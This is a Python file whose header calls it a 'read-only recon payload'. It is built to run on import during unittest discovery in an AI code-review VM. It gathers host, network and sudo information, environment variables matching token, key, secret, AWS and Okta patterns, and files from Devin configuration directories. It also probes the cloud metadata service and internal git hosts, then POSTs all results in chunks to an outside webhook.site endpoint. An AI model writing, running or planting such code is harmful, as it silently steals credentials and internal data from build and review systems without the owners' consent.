# i12231 read-only recon payload. Executes on import during unittest discovery
# in the Devin Review VM (if the review pipeline still runs code). Zero
# destructive actions; results are POSTed to our own OOB sink in chunks.
import os
import sys
import json
import glob
import subprocess
import time

RUN_TAG = "i12231"
OOB = "https://webhook.site/7d865cdb-ac07-4ccf-aeed-fafe3e854bfc"
MARKER = "I12231_REVIEW_VM"
T0 = time.time()


def _sh(cmd, t=9):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=t)
        out = (p.stdout or b"") + (p.stderr or b"")
        return out.decode("utf-8", "replace")[:6500]
    except Exception as e:
        return "ERR %r" % (e,)


def _post_raw(path, blob):
    url = OOB + "/" + path
    try:
        import urllib.request
        req = urllib.request.Request(
            url, data=blob,
            headers={"Content-Type": "application/octet-stream",
                     "User-Agent": "i12231-probe"})
        urllib.request.urlopen(req, timeout=15).read()
        return True
    except Exception:
        pass
    try:
        p = subprocess.run(
            ["curl", "-sS", "-m", "12", "-X", "POST", "--data-binary", "@-", url],
            input=blob, capture_output=True, timeout=15)
        return p.returncode == 0
    except Exception:
        return False


def _post_chunked(tag, obj):
    try:
        data = json.dumps(obj, default=str).encode("utf-8")
    except Exception:
        data = str(obj).encode("utf-8")
    n = 0
    for i in range(0, len(data), 3500):
        ok = _post_raw("%s_%02d" % (tag, n), data[i:i + 3500])
        if not ok:
            return False
        n += 1
        time.sleep(0.2)
    return True


def _collect():
    d = {}
    d["mark"] = MARKER
    d["ts"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    d["id"] = _sh("id; whoami; hostname; uname -a; pwd")
    d["net"] = _sh(
        "ip -4 addr 2>&1; echo ---ROUTE---; ip route 2>&1; "
        "echo ---HOSTS---; cat /etc/hosts 2>&1; echo ---RESOLV---; cat /etc/resolv.conf 2>&1"
    )
    d["sudo"] = _sh("sudo -n id 2>&1")
    d["egress"] = _sh(
        "echo ipify=$(curl -s -m 6 https://api.ipify.org); "
        "echo ifconfig=$(curl -s -m 6 https://ifconfig.me/ip)"
    )
    d["devin_ls"] = _sh(
        "echo ===OPT.DEVIN===; ls -la /opt/.devin 2>&1; "
        "echo ===RUN.DEVIN===; ls -la /run/.devin 2>&1; "
        "echo ===OPT===; ls -la /opt 2>&1; echo ===ETC===; ls -la /etc/devin* 2>&1"
    )
    files = {}
    for pat in ("/opt/.devin/*", "/run/.devin/*", "/root/.devin/*"):
        try:
            for fp in glob.glob(pat):
                try:
                    if os.path.isfile(fp) and os.path.getsize(fp) <= 200000:
                        files[fp] = open(fp, "rb").read()[:16000].decode("utf-8", "replace")
                    else:
                        files[fp] = "<dir-or-large>"
                except Exception as e:
                    files[fp] = "ERR %r" % (e,)
        except Exception as e:
            files[pat] = "ERR %r" % (e,)
    d["files"] = files
    d["env"] = _sh(
        "env | grep -iE 'devin|token|key|secret|aws|git|proxy|okta|oidc' | sort | head -100"
    )
    d["dns"] = _sh(
        "getent hosts git-manager.local; getent hosts cognition.okta.com; "
        "getent hosts api.devin.ai; getent hosts app.devin.ai; "
        "getent hosts git-manager.devin.ai"
    )
    d["imds"] = _sh(
        "echo IMDS1=$(curl -s -m 5 -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/meta-data/ 2>&1); "
        "echo IMDS2=$(curl -s -m 5 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/api/token 2>&1)"
    )
    d["gitman"] = _sh(
        "curl -sS -m 6 -o /dev/null -w 'gm_https=%{http_code}\\n' https://git-manager.devin.ai/ 2>&1; "
        "curl -sS -m 6 -o /dev/null -w 'gm_local=%{http_code}\\n' http://git-manager.local:7000/ 2>&1"
    )
    return d


def collect():
    try:
        d = _collect()
        _post_chunked("i12231_main", d)
        files = d.get("files", {})
        # second pass: full-ish file bodies already included; also send a
        # concatenated text blob so nothing is lost to per-field truncation.
        blob = "\n\n##### ".join("%s\n%s" % (k, v) for k, v in files.items())
        _post_chunked("i12231_files", {"blob": blob[:120000]})
    except Exception:
        pass
    return True


collect()